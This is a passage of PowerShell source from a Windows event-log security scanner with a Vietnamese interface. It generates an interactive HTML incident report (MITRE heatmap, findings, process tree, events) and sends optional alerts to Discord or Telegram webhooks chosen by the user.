    $safeEvents   = @($ScanReport.Events | Select-Object -First 120 | Select-Object TimeLocal, Severity, Channel, EventId, Title, Summary, DecodedCommand)
    $safeReality  = if ($ScanReport.PSObject.Properties['HostReality']) { $ScanReport.HostReality } else { $null }

    $bundleObj = [pscustomobject]@{
        verdict     = $ScanReport.Verdict
        hostReality = $safeReality
        caseRecord  = $CaseRecord
        findings    = $safeFindings
        tree        = $safeTree
        mitre       = $safeMitre
        rarity      = $safeRarity
        events      = $safeEvents
    }
    $bundleJson = (ConvertTo-Json -InputObject $bundleObj -Depth 7 -Compress) -replace '<', '\u003c' -replace '>', '\u003e' -replace '</', '<\/'

    $html = @"
<!DOCTYPE html>
<html lang="vi">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>WinLogCollector Interactive Security Report — $(ConvertTo-SafeHtml $ScanReport.Computer)</title>
<style>
  * { box-sizing:border-box; }
  html, body { max-width:100%; overflow-x:hidden; }
  body { font-family:'Segoe UI',system-ui,sans-serif; background:#080c14; color:#e2e8f0; margin:0; padding:24px; line-height:1.5; }
  .wrap { max-width:1240px; width:100%; margin:0 auto; overflow-x:hidden; }
  .hdr { display:flex; justify-content:space-between; align-items:center; border-bottom:1px solid #1e293b; padding-bottom:16px; margin-bottom:20px; flex-wrap:wrap; gap:12px; }
  .hdr h1 { margin:0; font-size:23px; color:#f8fafc; }
  .sub { color:#94a3b8; font-size:13px; margin-top:4px; }
  .score { text-align:right; }
  .score-n { font-size:38px; font-weight:800; color:$scoreColor; line-height:1; }
  .score-s { font-size:12px; font-weight:800; color:$scoreColor; letter-spacing:1px; }
  .kpis { display:grid; grid-template-columns:repeat(4,1fr); gap:12px; margin-bottom:18px; }
  .kpi { background:#111827; border:1px solid #1e293b; border-radius:12px; padding:14px 16px; }
  .kpi .k { font-size:11.5px; color:#94a3b8; text-transform:uppercase; }
  .kpi .v { font-size:24px; font-weight:800; margin-top:4px; }
  .sec { background:#111827; border:1px solid #1e293b; border-radius:12px; padding:16px 18px; margin-bottom:18px; }
  .sec h2 { margin:0 0 12px 0; font-size:15.5px; color:#f8fafc; }
  .matrix { display:grid; grid-template-columns:repeat(9,minmax(0,1fr)); gap:8px; }
  @media (max-width:1080px) { .matrix { grid-template-columns:repeat(3,minmax(0,1fr)); } }
  .tactic { background:#0f172a; border:1px solid #1e293b; border-radius:8px; padding:8px; }
  .tactic-h { font-size:11px; font-weight:700; color:#94a3b8; margin-bottom:6px; text-transform:uppercase; }
  .tech { display:block; width:100%; text-align:left; border:none; border-radius:6px; padding:5px 7px; margin-bottom:4px; font-size:11.5px; font-weight:700; cursor:pointer; }
  .tech.critical { background:#7f1d1d; color:#fecaca; }
  .tech.high { background:#7c2d12; color:#fed7aa; }
  .tech.medium { background:#713f12; color:#fef08a; }
  .tech.low { background:#0c4a6e; color:#bae6fd; }
  .toolbar { display:flex; gap:8px; margin-bottom:12px; flex-wrap:wrap; align-items:center; }
  .inp { background:#0f172a; border:1px solid #334155; color:#f8fafc; border-radius:8px; padding:7px 11px; font-size:13px; flex:1; min-width:200px; }
  .fbtn { background:#1e293b; color:#cbd5e1; border:none; border-radius:7px; padding:6px 11px; font-size:12px; font-weight:600; cursor:pointer; }
  .fbtn.active { background:#3b82f6; color:#fff; }
  .card-f { background:#0f172a; border:1px solid #1e293b; border-left:4px solid #64748b; border-radius:8px; padding:13px 15px; margin-bottom:10px; overflow-wrap:anywhere; }
  .card-f.critical { border-left-color:#ef4444; }
  .card-f.high { border-left-color:#f97316; }
  .card-f.medium { border-left-color:#eab308; }
  .card-f.low { border-left-color:#38bdf8; }
  .badge { display:inline-block; padding:2px 8px; border-radius:999px; font-size:11px; font-weight:700; margin-right:5px; }
  .badge.critical { background:#7f1d1d; color:#fecaca; }
  .badge.high { background:#7c2d12; color:#fed7aa; }
  .badge.medium { background:#713f12; color:#fef08a; }
  .badge.low { background:#0c4a6e; color:#bae6fd; }
  .badge.info { background:#1e293b; color:#94a3b8; }
  .badge.mitre { background:#312e81; color:#c7d2fe; }
  .decoded { background:#172554; border:1px solid #1d4ed8; color:#bfdbfe; padding:8px 10px; border-radius:6px; margin-top:6px; font-family:Consolas,monospace; font-size:12px; overflow-wrap:anywhere; }
  code { background:#1e293b; color:#93c5fd; padding:2px 6px; border-radius:4px; font-family:Consolas,monospace; font-size:12px; overflow-wrap:break-word; word-break:normal; }
  table { width:100%; border-collapse:collapse; font-size:12.5px; table-layout:fixed; }
  th, td { text-align:left; padding:8px 10px; border-bottom:1px solid #1f2937; vertical-align:top; overflow-wrap:anywhere; }
  th { background:#0f172a; color:#94a3b8; }
  .tree-node { background:#0f172a; border:1px solid #1e293b; border-radius:8px; padding:10px 12px; margin-bottom:8px; font-family:Consolas,monospace; font-size:12.5px; }
  .verdict { background:#111827; border:1px solid #1e293b; border-left:5px solid #10b981; border-radius:12px; padding:18px 20px; margin-bottom:18px; }
  .verdict.critical { border-left-color:#ef4444; background:linear-gradient(135deg,#1f1016,#111827); }
  .verdict.high { border-left-color:#f97316; }
  .verdict.medium, .verdict.blindspot { border-left-color:#f59e0b; }
  .verdict-h { font-size:17px; font-weight:800; color:#f8fafc; margin:0 0 6px 0; }
  .v-grid { display:grid; grid-template-columns:1fr 1fr; gap:14px; margin-top:12px; }
  .v-panel { background:#0f172a; border:1px solid #1e293b; border-radius:8px; padding:12px 14px; min-width:0; overflow-wrap:anywhere; }
  .v-panel h3 { margin:0 0 8px 0; font-size:13px; color:#94a3b8; text-transform:uppercase; }
  .v-step { margin-bottom:8px; font-size:13px; overflow-wrap:anywhere; }
  .v-blind { background:#1e1b10; border:1px solid #78350f; color:#fde68a; border-radius:8px; padding:10px 12px; margin-top:10px; font-size:12.5px; }
  .hr-grid { display:grid; grid-template-columns:repeat(3,1fr); gap:12px; margin-bottom:18px; }
  .hr-card { background:#111827; border:1px solid #1e293b; border-radius:12px; padding:14px 16px; min-width:0; overflow-wrap:anywhere; }
  .hr-card h3 { margin:0 0 8px 0; font-size:13px; color:#94a3b8; text-transform:uppercase; }
  .hr-row { display:flex; justify-content:space-between; gap:8px; font-size:12.5px; padding:4px 0; border-bottom:1px solid #1e293b; }
  .hr-row:last-child { border-bottom:none; }
  .fp-tp { display:grid; grid-template-columns:1fr 1fr; gap:8px; margin-top:8px; }
  .fp-box { background:#06281e; border:1px solid #065f46; color:#a7f3d0; border-radius:7px; padding:7px 10px; font-size:12px; }
  .tp-box { background:#2a0f14; border:1px solid #7f1d1d; color:#fecaca; border-radius:7px; padding:7px 10px; font-size:12px; }
  .badge.ok { background:#064e3b; color:#6ee7b7; }
  @media (max-width:840px) { .v-grid, .hr-grid, .fp-tp { grid-template-columns:1fr; } }
  @media print { body { background:#fff; color:#111; } .sec,.kpi,.card-f,.tactic,.tree-node,.verdict,.v-panel { background:#fff; border-color:#ccc; } .toolbar { display:none; } }
</style>
</head>
<body>
<div class="wrap">
  <div class="hdr">
    <div>
      <h1>Báo cáo An ninh Tương tác — $(ConvertTo-SafeHtml $ScanReport.Computer)</h1>
      <div class="sub">Nguồn: $(ConvertTo-SafeHtml $ScanReport.SourceLabel) · Thời điểm tạo: $(ConvertTo-SafeHtml $ScanReport.ScannedAtLocal) · Rules: $($ScanReport.RulesLoaded)</div>
    </div>
    <div class="score">
      <div class="score-n">$($ScanReport.SecurityScore)/100</div>
      <div class="score-s">$(ConvertTo-SafeHtml $scoreStatusText)</div>
    </div>
  </div>

  <div id="verdictBox"></div>
  <div id="hostRealityBox"></div>

  <div class="kpis">
    <div class="kpi"><div class="k">Critical / High</div><div class="v">$($ScanReport.CriticalCount) / $($ScanReport.HighCount)</div></div>
    <div class="kpi"><div class="k">Sự kiện phân tích</div><div class="v">$($ScanReport.TotalEvents)</div></div>
    <div class="kpi"><div class="k">Đăng nhập OK / Sai</div><div class="v">$($ScanReport.LogonSuccess) / $($ScanReport.LogonFailed)</div></div>
    <div class="kpi"><div class="k">Tổng phát hiện</div><div class="v">$(@($ScanReport.Findings).Count)</div></div>
  </div>

  <div class="sec">
    <h2>1. Ma trận MITRE ATT&amp;CK Heatmap (Bấm vào kỹ thuật để lọc phát hiện)</h2>
    <div id="mitreBox" class="matrix"></div>
  </div>

  <div class="sec">
    <h2>2. Phát hiện Bảo mật, Giải mã Base64 &amp; Khuyến nghị</h2>
    <div class="toolbar">
      <input id="qFind" class="inp" placeholder="Lọc phát hiện theo từ khóa, MITRE, lệnh, user...">
      <button class="fbtn active" data-sev="ALL">Tất cả</button>
      <button class="fbtn" data-sev="Critical">Critical</button>
      <button class="fbtn" data-sev="High">High</button>
      <button class="fbtn" data-sev="Medium">Medium</button>
      <button class="fbtn" data-sev="Low">Low</button>
      <button id="btnResetMitre" class="fbtn">Xóa lọc MITRE</button>
    </div>
    <div id="findingsBox"></div>
  </div>

  <div class="sec">
    <h2>3. Cây Tiến trình (Process Lineage)</h2>
    <div id="treeBox"></div>
  </div>

  <div class="sec">
    <h2>4. Phân tích Độ hiếm (Rarity Stacking) &amp; Sự kiện gần nhất</h2>
    <div id="rarityBox" style="margin-bottom:12px"></div>
    <div style="overflow-x:auto"><table><thead><tr><th>Thời gian</th><th>Mức độ</th><th>Kênh</th><th>ID</th><th>Ý nghĩa</th><th>Tóm tắt</th></tr></thead><tbody id="evBody"></tbody></table></div>
  </div>
</div>
"@

    $htmlScript = @'
<script>
const DATA = __WLC_DATA__;
let sevF = "ALL", mitreF = "";
const asArr = v => {
  if (Array.isArray(v)) return v.filter(x => x !== null && x !== undefined);
  if (!v) return [];
  if (typeof v === "object") {
    if (Array.isArray(v.value)) return v.value.filter(x => x !== null && x !== undefined);
    if (Object.keys(v).length === 0) return [];
    return [v];
  }
  return [v];
};
const esc = s => String(s ?? "").replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;").replace(/'/g,"&#39;");

function renderHostReality(){
  const hr = DATA.hostReality;
  const box = document.getElementById("hostRealityBox");
  if(!hr || !box) return;
  const h = hr.Health || {}, p = hr.Privilege || {}, po = hr.Posture || {};
  const topIss = asArr(h.TopIssues).map(i => `<div class="hr-row"><span>${esc(i.Provider)}</span><span class="badge medium">${i.Count}</span></div>`).join("") || '<div style="font-size:12px;color:#86efac">Không có lỗi ứng dụng/hệ thống nổi bật.</div>';
  const admTxt = p.AdminReadable ? asArr(p.AdminNames).join(", ") : "Không đọc được";
  const riskyHtml = asArr(p.RiskyItems).length ? `<div style="margin-top:6px;font-size:11.5px;color:#fecaca">${asArr(p.RiskyItems).map(x=>`• ${esc(x)}`).join("<br>")}</div>` : '<div style="margin-top:6px;font-size:12px;color:#86efac">Không có mục khởi động từ thư mục rủi ro.</div>';
  const defCls = po.DefenderState === "ok" ? "ok" : (po.DefenderState === "bad" ? "critical" : "medium");
  const fwCls = po.FirewallState === "ok" ? "ok" : (po.FirewallState === "bad" ? "critical" : "medium");
  box.innerHTML = `<div class="hr-grid">
    <div class="hr-card">
      <h3>1. Sức khỏe &amp; Lỗi Hệ thống</h3>
      <div class="hr-row"><span>Lỗi (Error/Critical)</span><strong>${h.ErrorCount ?? 0}</strong></div>
      <div class="hr-row"><span>Cảnh báo (Warning)</span><strong>${h.WarningCount ?? 0}</strong></div>
      <div class="hr-row"><span>Tắt máy đột ngột (6008)</span><strong>${h.UnexpectedShutdownCount ?? 0}</strong></div>
      <div style="margin-top:8px">${topIss}</div>
    </div>
    <div class="hr-card">
      <h3>2. Quyền Admin &amp; Tự khởi động</h3>
      <div class="hr-row"><span>Tài khoản Administrators</span><strong>${p.AdminReadable ? (p.AdminCount ?? 0) : "Không rõ"}</strong></div>
      <div style="font-size:11.5px;color:#94a3b8;margin-bottom:6px">${esc(admTxt)}</div>
      <div class="hr-row"><span>Startup RunKeys / Tasks / Svcs</span><strong>${p.RunKeysCount ?? 0} / ${p.ScheduledTasksCount ?? 0} / ${p.NonSystemSvcsCount ?? 0}</strong></div>
      <div class="hr-row"><span>Mục chạy từ thư mục rủi ro</span><span class="badge ${(p.RiskyStartupCount||0)>0?'critical':'ok'}">${p.RiskyStartupCount ?? 0}</span></div>
      ${riskyHtml}
    </div>
    <div class="hr-card">
      <h3>3. Phòng vệ &amp; Độ phủ thật (${po.VisibilityPct ?? 0}%)</h3>
      <div class="hr-row"><span>Windows Defender</span><span class="badge ${defCls}">${esc(po.DefenderStatus || "Không rõ")}</span></div>
      <div class="hr-row"><span>Windows Firewall</span><span class="badge ${fwCls}">${esc(po.FirewallStatus || "Không rõ")}</span></div>
      <div class="hr-row"><span>Kênh Security (Admin)</span><span class="badge ${po.SecurityChannelOk?'ok':'medium'}">${po.SecurityChannelOk?'Đã mở':'Đang khóa'}</span></div>
      <div class="hr-row"><span>Audit 4688 CommandLine</span><span class="badge ${po.AuditCmdLine4688?'ok':'medium'}">${po.AuditCmdLine4688?'Bật':'Tắt'}</span></div>
      <div class="hr-row"><span>PS 4104 / Sysmon</span><span class="badge info">${po.PsScriptBlock4104?'4104 Bật':'4104 Mặc định'} · ${po.SysmonInstalled?'Có Sysmon':'Chưa có'}</span></div>
    </div>
  </div>`;
}

function renderVerdict(){
  const v = DATA.verdict;
  if(!v) return;
  const lv = (v.Level||"ok").toLowerCase();
  const cr = DATA.caseRecord || null;
  const doneSet = new Set(cr ? asArr(cr.completedKeys) : []);
  const story = asArr(v.StorySteps).map(s=>`<div class="v-step"><strong>${esc(s.Stage)}:</strong> ${esc(s.Detail)}</div>`).join("");
  const acts = asArr(v.Actions).map(a=>{
    const isDone = a.ActionKey && doneSet.has(a.ActionKey);
    const phaseTag = a.Phase ? `<span class="badge mitre">${esc(a.Phase)}</span>` : "";
    const doneTag = isDone ? `<span class="badge ok">✓ Đã làm</span>` : "";
    return `<div class="v-step" style="${isDone?'opacity:.82':''}">${doneTag}${phaseTag}<span class="badge ${a.Priority==='KHẨN CẤP'?'critical':a.Priority==='CAO'?'high':'info'}">Bước ${a.Step} · ${esc(a.Priority)}</span> <strong>${esc(a.Title)}</strong>${a.Command?`<div style="margin-top:4px"><code>${esc(a.Command)}</code></div>`:""}${a.Note?`<div style="margin-top:3px;font-size:12px;color:#94a3b8">${esc(a.Note)}</div>`:""}</div>`;
  }).join("");
  const dispMap = { Open:"Chưa chốt", TruePositive:"True Positive — Tấn công thật", FalsePositive:"False Positive — Báo nhầm", Escalate:"Chuyển tuyến trên (Tier 2)", Benign:"Bình thường / Không có sự cố" };
  const actList = asArr(v.Actions);
  const matchedDone = actList.filter(a => a.ActionKey && doneSet.has(a.ActionKey)).length;
  const caseHtml = (cr && (cr.analyst || cr.notes || (cr.disposition && cr.disposition !== "Open") || matchedDone > 0))
    ? `<div class="v-panel" style="margin-top:12px"><h3>Hồ sơ Bàn giao Sự cố (ISO/IEC 27035)</h3>
        <div class="v-step"><strong>Kết luận:</strong> <span class="badge ${cr.disposition==='TruePositive'?'critical':cr.disposition==='Escalate'?'high':cr.disposition==='Benign'||cr.disposition==='FalsePositive'?'ok':'info'}">${esc(dispMap[cr.disposition] || cr.disposition || "Chưa chốt")}</span> · <strong>Người xử lý:</strong> ${esc(cr.analyst || "Chưa ghi")} · <strong>Tiến độ Playbook:</strong> ${matchedDone}/${actList.length} bước${cr.updatedAtLocal ? ` · <span style="color:#94a3b8">${esc(cr.updatedAtLocal)}</span>` : ""}</div>
        ${cr.notes ? `<div class="v-step" style="white-space:pre-wrap"><strong>Ghi chú bàn giao:</strong> ${esc(cr.notes)}</div>` : ""}
      </div>`
    : "";
  const sus = asArr(v.Suspects).map(s=>`<span class="badge high">${esc(s.Type)}: ${esc(s.Value)} (${s.Alerts})</span>`).join(" ");
  const bs = asArr(v.BlindSpots);
  const blindHtml = bs.length ? `<div class="v-blind"><strong>Lưu ý điểm mù dữ liệu (Độ tin cậy: ${esc(v.ConfidenceLevel)}):</strong><ul style="margin:6px 0 0 18px;padding:0">${bs.map(x=>`<li>${esc(x)}</li>`).join("")}</ul></div>` : `<div style="margin-top:8px;font-size:12.5px;color:#86efac">Độ tin cậy nguồn log: <strong>${esc(v.ConfidenceLevel)}</strong></div>`;
  document.getElementById("verdictBox").innerHTML = `<div class="verdict ${lv}">
    <div style="font-size:11.5px;font-weight:700;color:#94a3b8;text-transform:uppercase;letter-spacing:.6px;margin-bottom:4px">KẾT LUẬN NHANH (ĐỌC PHẦN NÀY TRƯỚC)</div>
    <div class="verdict-h">${esc(v.Headline)}</div>
    <div style="color:#cbd5e1;font-size:13.5px">${esc(v.Explanation)}</div>
    ${sus ? `<div style="margin-top:10px"><strong style="font-size:12.5px;color:#94a3b8">Đối tượng nghi vấn chính:</strong> ${sus}</div>` : ""}
    ${blindHtml}
    <div class="v-grid">
      <div class="v-panel"><h3>Chuyện gì đã xảy ra? (Diễn biến tóm tắt)</h3>${story}</div>
      <div class="v-panel"><h3>Playbook ứng cứu NIST SP 800-61 (1 → 2 → 3)</h3>${acts}</div>
    </div>
    ${caseHtml}
  </div>`;
}
function renderMitre(){
  const mBox = document.getElementById("mitreBox");
  const rows = asArr(DATA.mitre);
  const activeCnt = rows.filter(t => (t.HitCount || 0) > 0).length;
  if (activeCnt === 0) {
    mBox.className = "";
    mBox.innerHTML = '<div style="font-size:13px;color:#94a3b8">0/9 giai đoạn MITRE ATT&amp;CK kích hoạt trong lần quét này.</div>';
    return;
  }
  mBox.className = "matrix";
  mBox.innerHTML = rows.map(t => {
    const techs = asArr(t.Techniques).map(x => `<button type="button" class="tech ${esc(x.Severity).toLowerCase()}" data-tech="${esc(x.Technique)}">${esc(x.Technique)} (${x.Count})</button>`).join("") || '<div style="font-size:11px;color:#475569">--</div>';
    return `<div class="tactic"><div class="tactic-h">${esc(t.Tactic)}</div>${techs}</div>`;
  }).join("");
  mBox.querySelectorAll(".tech[data-tech]").forEach(btn => {
    btn.addEventListener("click", () => { mitreF = btn.dataset.tech; renderFindings(); });
  });
}
function renderFindings(){
  const q = (document.getElementById("qFind").value||"").toLowerCase();
  const list = asArr(DATA.findings).filter(f => {
    if(sevF !== "ALL" && f.Severity !== sevF) return false;
    if(mitreF && f.Mitre !== mitreF) return false;
    if(q && !`${f.RuleId} ${f.Mitre} ${f.Title} ${f.Description} ${f.Evidence} ${f.DecodedCommand||""}`.toLowerCase().includes(q)) return false;
    return true;
  });
  document.getElementById("findingsBox").innerHTML = list.length ? list.map(f => {
    const c = esc((f.Severity||"info").toLowerCase());
    const st = f.Status || "Open";
    const stBadge = st === "FalsePositive" ? '<span class="badge ok">Báo động giả</span>' : (st === "Resolved" ? '<span class="badge ok">Đã xử lý</span>' : (st === "Investigating" ? '<span class="badge medium">Đang xem</span>' : ""));
    const dec = f.DecodedCommand ? `<div class="decoded"><strong>[Auto-Decoded Base64]:</strong> ${esc(f.DecodedCommand)}</div>` : "";
    const fptp = (f.WhenNormal || f.WhenDanger) ? `<div class="fp-tp"><div class="fp-box"><strong>Khi nào là bình thường (An toàn):</strong> ${esc(f.WhenNormal||"--")}</div><div class="tp-box"><strong>Khi nào là nguy hiểm thật:</strong> ${esc(f.WhenDanger||"--")}</div></div>` : "";
    return `<div class="card-f ${c}" style="${st==='FalsePositive'||st==='Resolved'?'opacity:.72':''}">
      <div><span class="badge ${c}">${esc(f.Severity)}</span><span class="badge info">${esc(f.RuleId)}</span>${f.Mitre?`<span class="badge mitre">MITRE ${esc(f.Mitre)}</span>`:""}${stBadge}<span style="float:right;color:#64748b;font-size:12px">${esc(f.TimeLocal||"")}</span></div>
      <h3 style="margin:6px 0 4px 0;font-size:15px">${esc(f.Title)}</h3>
      <p style="margin:0 0 6px 0;color:#cbd5e1;font-size:13px">${esc(f.Description)}</p>
      <div style="font-size:12px;color:#94a3b8"><strong>Bằng chứng:</strong> <code>${esc(f.Evidence)}</code></div>
      ${dec}
      ${fptp}
      <div style="font-size:12px;color:#94a3b8;margin-top:6px"><strong>Khuyến nghị:</strong> ${esc(f.Remediation)}</div>
    </div>`;
  }).join("") : '<div style="padding:14px;color:#86efac">Không có phát hiện nào khớp bộ lọc.</div>';
}
function renderRarity(){
  const rBox = document.getElementById("rarityBox");
  const rArr = asArr(DATA.rarity).slice(0, 12);
  if (!rBox || !rArr.length) return;
  rBox.innerHTML = `<div style="font-size:12px;color:#94a3b8;margin-bottom:6px"><strong>Thực thể hiếm nhất (Rarity Stacking):</strong></div>` +
    rArr.map(r => `<span class="badge ${r.Alerts>0?'high':'info'}">${esc(r.Category)}: ${esc(r.Name)} (${r.Count} lần${r.Alerts>0?`, ${r.Alerts} cảnh báo`:""})</span>`).join(" ");
}
function renderTree(){
  const tr = asArr(DATA.tree);
  document.getElementById("treeBox").innerHTML = tr.length ? tr.map(n => `
    <div class="tree-node">
      <span class="badge ${esc((n.Severity||"info").toLowerCase())}">${esc(n.Severity)}</span>
      <strong>${esc(n.ParentName)}</strong> &rarr; <strong style="color:#38bdf8">${esc(n.ProcessName)}</strong>
      ${asArr(n.Flags).map(fl=>`<span class="badge critical">${esc(fl)}</span>`).join("")}
      <div style="color:#94a3b8;margin-top:4px">${esc(n.CommandLine||n.FullPath)}</div>
      ${n.DecodedCommand?`<div class="decoded">[Decoded]: ${esc(n.DecodedCommand)}</div>`:""}
    </div>`).join("") : '<div style="color:#64748b;font-size:13px">Chưa có sự kiện tạo tiến trình (Event 4688 / Sysmon 1) trong bộ log này.</div>';
}
function renderEvents(){
  document.getElementById("evBody").innerHTML = asArr(DATA.events).map(e => `<tr>
    <td>${esc(e.TimeLocal)}</td><td><span class="badge ${(e.Severity||"info").toLowerCase()}">${esc(e.Severity)}</span></td>
    <td>${esc(e.Channel)}</td><td><strong>${e.EventId}</strong></td><td>${esc(e.Title)}</td><td>${esc(e.Summary)}</td></tr>`).join("");
}
document.querySelectorAll(".fbtn[data-sev]").forEach(b=>b.addEventListener("click",()=>{
  document.querySelectorAll(".fbtn[data-sev]").forEach(x=>x.classList.remove("active"));
  b.classList.add("active"); sevF=b.dataset.sev; renderFindings();
}));
document.getElementById("btnResetMitre").addEventListener("click",()=>{ mitreF=""; renderFindings(); });
document.getElementById("qFind").addEventListener("input", renderFindings);
renderVerdict(); renderHostReality(); renderMitre(); renderFindings(); renderTree(); renderRarity(); renderEvents();
</script>
</body>
</html>
'@

    $html = $html + "`n" + $htmlScript.Replace('__WLC_DATA__', $bundleJson)

    $dir = Split-Path -Path $OutputPath -Parent
    if ($dir -and -not (Test-Path -LiteralPath $dir)) {
        New-Item -Path $dir -ItemType Directory -Force | Out-Null
    }
    $tmp = "$OutputPath.tmp"
    [System.IO.File]::WriteAllText($tmp, $html, [System.Text.UTF8Encoding]::new($false))
    Move-Item -LiteralPath $tmp -Destination $OutputPath -Force
    return [pscustomobject]@{ Success = $true; Path = $OutputPath; FindingsCount = @($ScanReport.Findings).Count }
}

function global:Send-WinLogAlertWebhook {
    param(
        [Parameter(Mandatory)][hashtable]$AlertConfig,
        [Parameter(Mandatory)][string]$Title,
        [Parameter(Mandatory)][string]$Body,
        [string]$Severity = "High"
    )

    $results = [System.Collections.Generic.List[string]]::new()
    $anySent = $false

    if ($AlertConfig.DiscordWebhookUrl -and $AlertConfig.DiscordWebhookUrl -match '^https://') {
        try {
            $colorDec = switch ($Severity) { "Critical" { 15158332 } "High" { 15105570 } default { 3447003 } }
            $payload = @{
                username = "WinLogCollector"
                embeds   = @(
                    @{
                        title       = "[$($Severity.ToUpper())] $Title"
                        description = $Body
                        color       = $colorDec
                        footer      = @{ text = "Host: $env:COMPUTERNAME" }
                    }
                )
            } | ConvertTo-Json -Depth 5
            $bytes = [System.Text.Encoding]::UTF8.GetBytes($payload)
            Invoke-RestMethod -Uri $AlertConfig.DiscordWebhookUrl -Method Post -ContentType "application/json; charset=utf-8" -Body $bytes -TimeoutSec 10 | Out-Null
            $anySent = $true
            $results.Add("Discord: OK")
        }
        catch {
            $results.Add("Discord FAIL: $($_.Exception.Message)")
        }
    }

    if ($AlertConfig.TelegramBotToken -and $AlertConfig.TelegramChatId) {
        try {
            $tgUrl = "https://api.telegram.org/bot$($AlertConfig.TelegramBotToken)/sendMessage"
            $tgBody = @{
                chat_id = [string]$AlertConfig.TelegramChatId
                text    = "[$($Severity.ToUpper())] $Title`nHost: $env:COMPUTERNAME`n$Body"
            } | ConvertTo-Json -Depth 3
            $bytes = [System.Text.Encoding]::UTF8.GetBytes($tgBody)
            Invoke-RestMethod -Uri $tgUrl -Method Post -ContentType "application/json; charset=utf-8" -Body $bytes -TimeoutSec 10 | Out-Null
            $anySent = $true
            $results.Add("Telegram: OK")
        }
        catch {
            $results.Add("Telegram FAIL: $($_.Exception.Message)")
        }
    }

    if ($results.Count -eq 0) {
        return [pscustomobject]@{ Success = $false; Detail = "Chưa cấu hình Discord Webhook hoặc Telegram Bot Token + Chat ID." }
    }
    return [pscustomobject]@{ Success = $anySent; Detail = ($results -join " | ") }
}
